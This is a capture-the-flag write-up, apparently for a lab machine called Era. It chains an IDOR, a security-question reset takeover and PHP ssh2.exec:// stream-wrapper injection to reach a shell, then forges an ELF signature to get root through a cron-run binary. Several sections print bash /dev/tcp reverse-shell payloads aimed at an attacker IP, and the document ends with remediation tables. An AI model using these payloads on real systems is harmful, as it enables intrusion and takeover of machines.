<img src="Images/Era%20-%20logo.png" width="240">

## Table of Contents

- [Recon](#recon)
    - [Nmap](#nmap)
    - [Web](#web)
    - [VHOST Discovery](#vhost-discovery)
- [Foothold](#foothold)
    - [Account Registration](#account-registration)
    - [Security Question Reset](#security-question-reset)
    - [File Upload and IDOR](#file-upload-and-idor)
    - [Source Code and Credentials](#source-code-and-credentials)
    - [Admin Takeover](#admin-takeover)
    - [Stream Wrapper Injection](#stream-wrapper-injection)
    - [RCE via the ssh2 Wrapper](#rce-via-the-ssh2-wrapper)
- [Privilege Escalation](#privilege-escalation)
    - [Enumeration](#enumeration)
    - [The monitor Binary and the Signature Check](#the-monitor-binary-and-the-signature-check)
    - [Bypassing the Signature Check](#bypassing-the-signature-check)
- [Findings](#findings)
- [Remediation](#remediation)
- [Cleanup](#cleanup)

---

# Attack Chain

```
└─► ffuf vhost → file.era.htb (PHP file-storage app) → self-registration
	 └─► IDOR on download.php?id= → leak site-backup.zip (source + filedb.sqlite) and signing.zip
		  └─► reset.php security-answer reset on admin_ef01cab31aa → admin login
			   └─► download.php format= stream-wrapper injection → ssh2.exec://eric:<REDACTED>@localhost → RCE as eric → user.txt
				    └─► devs-group-writable /opt/AV/periodic-checks/monitor run by root cron
					     └─► .text_sig check only verifies section presence (CWE-347) → copy section onto malicious ELF → root → root.txt
```

# Recon

## Nmap

```
nmap -sVC 10.129.*.* -oA scans/era

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://era.htb/
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

Two ports were exposed, FTP and HTTP. The web server redirected to `era.htb`, so we added it to our hosts file.

```
echo '10.129.*.* era.htb' | tee -a /etc/hosts
```

## Web

![Era - default web](Images/Era%20-%20default%20web.png)

The landing page was a static company site. It listed a few team members.

![Era - team members](Images/Era%20-%20team%20members.png)

## VHOST Discovery

We fuzzed for virtual hosts with `ffuf` and found one.

```
ffuf -c -w `fzf-wordlists` -H 'Host: FUZZ.era.htb' -u "http://era.htb/" -fs 154

file                    [Status: 200, Size: 6765, Words: 2608, Lines: 234, Duration: 30ms]
```

```
echo '10.129.*.* file.era.htb' | tee -a /etc/hosts
```

`file.era.htb` hosted Era's file storage application. It allowed uploading and managing files, logging in, and updating security questions. Wappalyzer reported the stack was PHP.

![Era - file vhost](Images/Era%20-%20file%20vhost.png)

# Foothold

## Account Registration

Content discovery on the vhost surfaced a hidden `register.php` endpoint, along with the rest of the application's pages.

```
ffuf -c -w /opt/lists/seclists/Discovery/Web-Content/raft-large-directories.txt -u "http://file.era.htb/FUZZ" -e .php -fs 6765

images                  [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 88ms]
logout.php              [Status: 200, Size: 70, Words: 6, Lines: 1, Duration: 53ms]
download.php            [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 42ms]
login.php               [Status: 200, Size: 9214, Words: 3701, Lines: 327, Duration: 54ms]
register.php            [Status: 200, Size: 3205, Words: 1094, Lines: 106, Duration: 54ms]
files                   [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 30ms]
assets                  [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 31ms]
upload.php              [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 30ms]
manage.php              [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 30ms]
layout.php              [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 31ms]
LICENSE                 [Status: 200, Size: 34524, Words: 5707, Lines: 663, Duration: 32ms]
reset.php               [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 29ms]
```

We registered an account through `register.php`, then logged in with it to reach the authenticated features.

![Era - register](Images/Era%20-%20register.png)

![Era - login success](Images/Era%20-%20login%20success.png)

## Security Question Reset

The application let us reset security-question answers.

![Era - reset security question 1](Images/Era%20-%20reset%20security%20question%201.png)

After submitting the form, the response was:

```
If the user exists, answers have been updated...
```

![Era - reset security question 2](Images/Era%20-%20reset%20security%20question%202.png)

The wording suggested the action was keyed on a user we could choose. The request in Burp looked like this:

```
POST /reset.php HTTP/1.1
Host: file.era.htb
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=qgr7857e477pvpsok9c8or2tud

username=hacked&new_answer1=hacked&new_answer2=hacked&new_answer3=hacked
```

Changing `username` to `administrator` returned the same message. So if a user existed, their security answers were overwritten, but we did not know any other account name yet.

```
username=administrator&new_answer1=hacked&new_answer2=hacked&new_answer3=hacked
```

## File Upload and IDOR

We tested the upload feature.

![Era - upload test](Images/Era%20-%20upload%20test.png)

It returned a link.

![Era - upload msg](Images/Era%20-%20upload%20msg.png)

Following the link downloaded the file through `download.php`.

![Era - download uploaded file](Images/Era%20-%20download%20uploaded%20file.png)

Replaying the request in Burp with the id changed to `9129` returned `File Not Found`. This looked like an IDOR, so we fuzzed the numeric id with `ffuf`, filtering out responses containing the `File Not Found` string.

```
seq 0 10000 > numbers.txt
```

```
ffuf -c -w numbers.txt -H 'Cookie: PHPSESSID=qgr7857e477pvpsok9c8or2tud' -u "http://file.era.htb/download.php?id=FUZZ" -fr "File Not Found"

54                      [Status: 200, Size: 6378, Words: 2552, Lines: 222, Duration: 37ms]
150                     [Status: 200, Size: 6366, Words: 2552, Lines: 222, Duration: 33ms]
9130                    [Status: 200, Size: 6367, Words: 2552, Lines: 222, Duration: 33ms]
```

Id `54` held `site-backup-30-08-24.zip` and id `150` held `signing.zip`. We downloaded both to inspect them.

## Source Code and Credentials

`signing.zip` contained a private key and a certificate configuration.

```
unzip signing.zip
Archive:  signing.zip
  inflating: key.pem
  inflating: x509.genkey
```

```
cat x509.genkey
[ req ]
default_bits = 2048
distinguished_name = req_distinguished_name
prompt = no
string_mask = utf8only
x509_extensions = myexts

[ req_distinguished_name ]
O = Era Inc.
CN = ELF verification
emailAddress = yurivich@era.com

[ myexts ]
basicConstraints=critical,CA:FALSE
keyUsage=digitalSignature
subjectKeyIdentifier=hash
authorityKeyIdentifier=keyid
```

`site-backup-30-08-24.zip` contained the application source code and a SQLite database.

```
unzip site-backup-30-08-24.zip
  inflating: download.php
  inflating: filedb.sqlite
  inflating: functions.global.php
  inflating: index.php
  inflating: manage.php
  inflating: register.php
  inflating: reset.php
  inflating: upload.php
  ...
```

`download.php` held an admin-only feature:

```php
<SNIP>
 // BETA (Currently only available to the admin) - Showcase file instead of downloading it
        } elseif ($_GET['show'] === "true" && $_SESSION['erauser'] === 1) {
                $format = isset($_GET['format']) ? $_GET['format'] : '';
                $file = $fetched[0];

                if (strpos($format, '://') !== false) {
                        $wrapper = $format;
                        header('Content-Type: application/octet-stream');
                } else {
                        $wrapper = '';
                        header('Content-Type: text/html');
                }

                try {
                        $file_content = fopen($wrapper ? $wrapper . $file : $file, 'r');
                        $full_path = $wrapper ? $wrapper . $file : $file;
                        // Debug Output
                        echo "Opening: " . $full_path . "\n";
                        echo $file_content;
                } catch (Exception $e) {
                        echo "Error reading file: " . $e->getMessage();
                }
<SNIP>
```

The endpoint let the user control the `format` parameter, which was used as a stream-wrapper prefix in the `fopen($format . $file, 'r')` call. As soon as `format` contained `://`, the application treated it as a PHP wrapper with no validation. With the admin session, an attacker could inject any wrapper, which exposed SSRF through `http://` and code execution through `expect://` or `phar://`. We needed the admin account first.

We dumped the database from the backup.

```
sqlite3 filedb.sqlite
sqlite> .tables
files  users
sqlite> select * from users;
1|admin_ef01cab31aa|<REDACTED>|600|Maria|Oliver|Ottawa
2|eric|<REDACTED>|-1|||
3|veronica|<REDACTED>|-1|||
4|yuri|<REDACTED>|-1|||
5|john|<REDACTED>|-1|||
6|ethan|<REDACTED>|-1|||
```

We cracked the hashes with `hashcat`.

```
hashcat -m 3200 hashes.txt /opt/wordlist/rockyou.txt

<REDACTED>:<REDACTED>
<REDACTED>:<REDACTED>
```

Only `eric:<REDACTED>` and `yuri:<REDACTED>` cracked. The admin hash did not.

## Admin Takeover

The database gave us the admin's real username, `admin_ef01cab31aa`. We reused the security-question reset abuse from earlier, this time targeting that account.

```
POST /reset.php HTTP/1.1
Host: file.era.htb
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=qgr7857e477pvpsok9c8or2tud

username=admin_ef01cab31aa&new_answer1=hacked&new_answer2=hacked&new_answer3=hacked
```

We then logged in through the security-question flow with our chosen answers, and it worked.

![Era - login admin success](Images/Era%20-%20login%20admin%20success.png)

![Era - admin dashboard](Images/Era%20-%20admin%20dashboard.png)

## Stream Wrapper Injection

With the admin session, the `format` wrapper injection in `download.php` was reachable. We did not know which wrappers were compiled in, so we probed.

`expect://` returned no execution. Testing `http://10.10.*.*/` against a listener confirmed the injection fired outbound and that egress TCP was allowed, which gave us an SSRF primitive and a way to validate wrapper behaviour.

To learn which extensions were actually installed, we logged in to FTP with the cracked credentials. `eric` did not work over FTP, but `yuri` did.

```
ftp era.htb
Name (era.htb:root): yuri
331 Please specify the password.
Password:
230 Login successful.
```

The FTP root exposed the PHP configuration, including the compiled extensions.

```
ftp> cd php8.1_conf
ftp> ls
...
-rw-r--r--    1 0        0          284936 Dec 08  2024 phar.so
...
-rw-r--r--    1 0        0          313912 Dec 08  2024 ssh2.so
...
```

There was no `expect.so`, which matched our failed test. Crucially, `ssh2.so` was present.

## RCE via the ssh2 Wrapper

SSH was not exposed on the target, so we could not log in as `yuri` or `eric` over SSH directly. But with the `ssh2` extension installed, the `ssh2.exec://` wrapper let us run commands over an SSH connection to `localhost` straight from the injection point. We passed `eric`'s credentials (after testing, `yuri` had fewer privileges) and a reverse-shell command. Spaces were encoded as `+` and `&` as `%26`.

```
ssh2.exec://eric:<REDACTED>@localhost:22/bash+-c+"bash+-i+>%26+/dev/tcp/10.10.*.*/6767+0>%261"
```

We needed to terminate the wrappers with `;` or `#` so the command would be executed.

![Era - reverse shell request burp](Images/Era%20-%20reverse%20shell%20request%20burp.png)

```
penelope -p 6767

eric@era:~$
```

We collected `user.txt`.

# Privilege Escalation

## Enumeration

`eric` had no sudo rights.

```
eric@era:~$ sudo -l
Sorry, user eric may not run sudo on era.
```

He was a member of the `devs` group.

```
eric@era:~$ id
uid=1000(eric) gid=1000(eric) groups=1000(eric),1001(devs)
```

We looked for files owned by that group.

```
eric@era:~$ find / -group devs 2>/dev/null
/opt/AV
/opt/AV/periodic-checks
/opt/AV/periodic-checks/monitor
/opt/AV/periodic-checks/status.log
```

Because the folder mentioned periodic checks, we pulled `pspy64` to watch for cron activity.

```
eric@era:/tmp$ wget http://10.10.*.*/pspy64
eric@era:/tmp$ chmod +x pspy64
eric@era:/tmp$ ./pspy64
```

## The monitor Binary and the Signature Check

`pspy64` showed a root cron running `/root/initiate_monitoring.sh`, which inspected the `monitor` binary before executing it.

```
2026/12/31 18:23:01 CMD: UID=0  PID=11642  | /bin/bash /root/initiate_monitoring.sh
2026/12/31 18:23:01 CMD: UID=0  PID=11645  | openssl asn1parse -inform DER -in text_sig_section.bin
2026/12/31 18:23:01 CMD: UID=0  PID=11652  | /opt/AV/periodic-checks/monitor
2026/12/31 18:23:04 CMD: UID=0  PID=11654  | rm -f text_sig_section.bin
```

The script dumped a non-standard ELF section named `.text_sig` from `monitor` with `objcopy`, parsed it with `openssl asn1parse`, checked it for the `Era Inc.` string, and then ran the binary as root.

`monitor` was a dynamically linked ELF.

```
eric@era:/tmp$ file /opt/AV/periodic-checks/monitor
/opt/AV/periodic-checks/monitor: ELF 64-bit LSB pie executable, x86-64, ... not stripped
```

It was writable by the `devs` group.

```
eric@era:/tmp$ ls -la /opt/AV/periodic-checks/monitor
-rwxrw---- 1 root devs 16544 Dec 31 18:25 /opt/AV/periodic-checks/monitor
```

So we could overwrite a binary that root would execute, but it had to carry a valid `.text_sig` section or the check would reject it.

## Bypassing the Signature Check

We first dumped the signature section from the legitimate binary.

```
eric@era:/tmp$ objcopy --dump-section .text_sig=text_sig /opt/AV/periodic-checks/monitor
```

We built a small ELF that ran our reverse-shell payload.

`shell.c`

```c
#include <stdlib.h>

int main(void) {
    system("/bin/bash -c 'bash -i >& /dev/tcp/10.10.*.*/6767 0>&1'");
    return 0;
}
```

```
gcc shell.c -o shell
```

Then we grafted the dumped signature section onto our binary.

```
objcopy --add-section .text_sig=text_sig shell
```

This worked because the check only verified that the `.text_sig` section was present and contained the expected string, not that the signature actually matched the binary's contents. Copying the section from the genuine `monitor` onto our payload was enough to pass it. An unsigned binary, by contrast, had been rejected with `[ERROR] Executable not signed. Tampering attempt detected. Skipping.`

Finally, we overwrote the binary executed by the root cron.

```
eric@era:/tmp$ cp shell /opt/AV/periodic-checks/monitor
```

On the next cron run, root executed our binary.

```
[+] [New Reverse Shell] => era 10.129.*.* Linux-x86_64  root(0)
(Penelope)> sessions 2

root@era:~# id
uid=0(root) gid=0(root) groups=0(root)
```

We collected `root.txt`.

> [!TIP]
> **Machine Rooted**

# Findings

| Finding                                                         | Severity | Impact                                                                                                                                            | Remediation                                                                                                                    |
| --------------------------------------------------------------- | -------- | ------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------ |
| Authentication bypass via security-question reset (`reset.php`) | Critical | Any account, including the admin, can be taken over because answers are reset for an attacker-supplied `username` with no verification            | Bind the reset to a verified token or an authenticated session; never act on an arbitrary `username` parameter                 |
| PHP stream-wrapper injection in `download.php` (`format`)       | High     | Unvalidated `format` is used as a stream-wrapper prefix in `fopen`, giving SSRF (`http://`) and remote code execution (`ssh2.exec://`, `phar://`) | Reject any input containing `://`, whitelist allowed files, and resolve paths with `realpath` confined to an allowed directory |
| IDOR in `download.php?id=`                                      | High     | Sequential, predictable ids let any user download other users' files, exposing a source backup, a private signing key and the user database       | Enforce per-object authorization and use unguessable identifiers                                                               |
| Sensitive data exposure (backup, signing key, DB in web root)   | High     | Full source disclosure, the ELF signing private key, and bcrypt password hashes were all reachable                                                | Keep backups and keys out of the web root; rotate the leaked signing key                                                       |
| Improper ELF signature verification (CWE-347)                   | High     | The check only tests for the presence of the `.text_sig` section and a static string, so a section copied from the genuine binary passes          | Verify the cryptographic signature against the binary's contents, not merely the section's existence                           |
| Over-permissive permissions on a root-executed binary (CWE-732) | High     | `monitor`, run by root via cron, is writable by the `devs` group, allowing a group member to escalate to root                                     | Remove group-write on root-executed binaries and apply least privilege                                                         |
| Weak, crackable credentials                                     | Medium   | Several bcrypt hashes fell to a rockyou run (`eric:<REDACTED>`, `yuri:<REDACTED>`)                                                                      | Enforce a strong password policy and rotate exposed credentials                                                                |

# Remediation

|Area|Recommendation|
|---|---|
|`download.php` wrapper injection|Drop the `format`/wrapper feature or strictly whitelist it; reject `://`; confine reads to an allowed directory with `realpath`|
|Account recovery|Rebuild `reset.php` around a verified, single-use token tied to the account owner; remove the attacker-controlled `username` behaviour|
|Access control|Enforce per-object authorization on `download.php` and replace sequential ids with unguessable ones|
|Data at rest|Remove source backups and signing material from the web root; rotate the leaked `key.pem`|
|Integrity check|Verify the ELF signature cryptographically against the binary, not by the mere presence of a `.text_sig` section|
|Filesystem permissions|Remove `devs` group-write on `/opt/AV/periodic-checks/monitor` and any other root-executed file|
|Credentials|Enforce a strong password policy and reset all accounts whose hashes were exposed|

# Cleanup

|Item|Action|
|---|---|
|`/opt/AV/periodic-checks/monitor`|Restore the original signed binary (it was overwritten)|
|`/tmp/pspy64`, `/tmp/shell`, `/tmp/shell.c`, `/tmp/text_sig`|Remove the uploaded and compiled artifacts|
|Test uploads on `file.era.htb`|Delete the files uploaded during testing|
|Modified security answers|Note that the answers for `admin_ef01cab31aa` (and the test account) were changed and cannot be restored to their original values|
|Reverse-shell sessions|Terminate the `eric` and `root` sessions started during exploitation|

<div align="center">
  <img src="Images/Era%20-%20pwned.png" width="600" alt="Era has been Pwned">
</div>
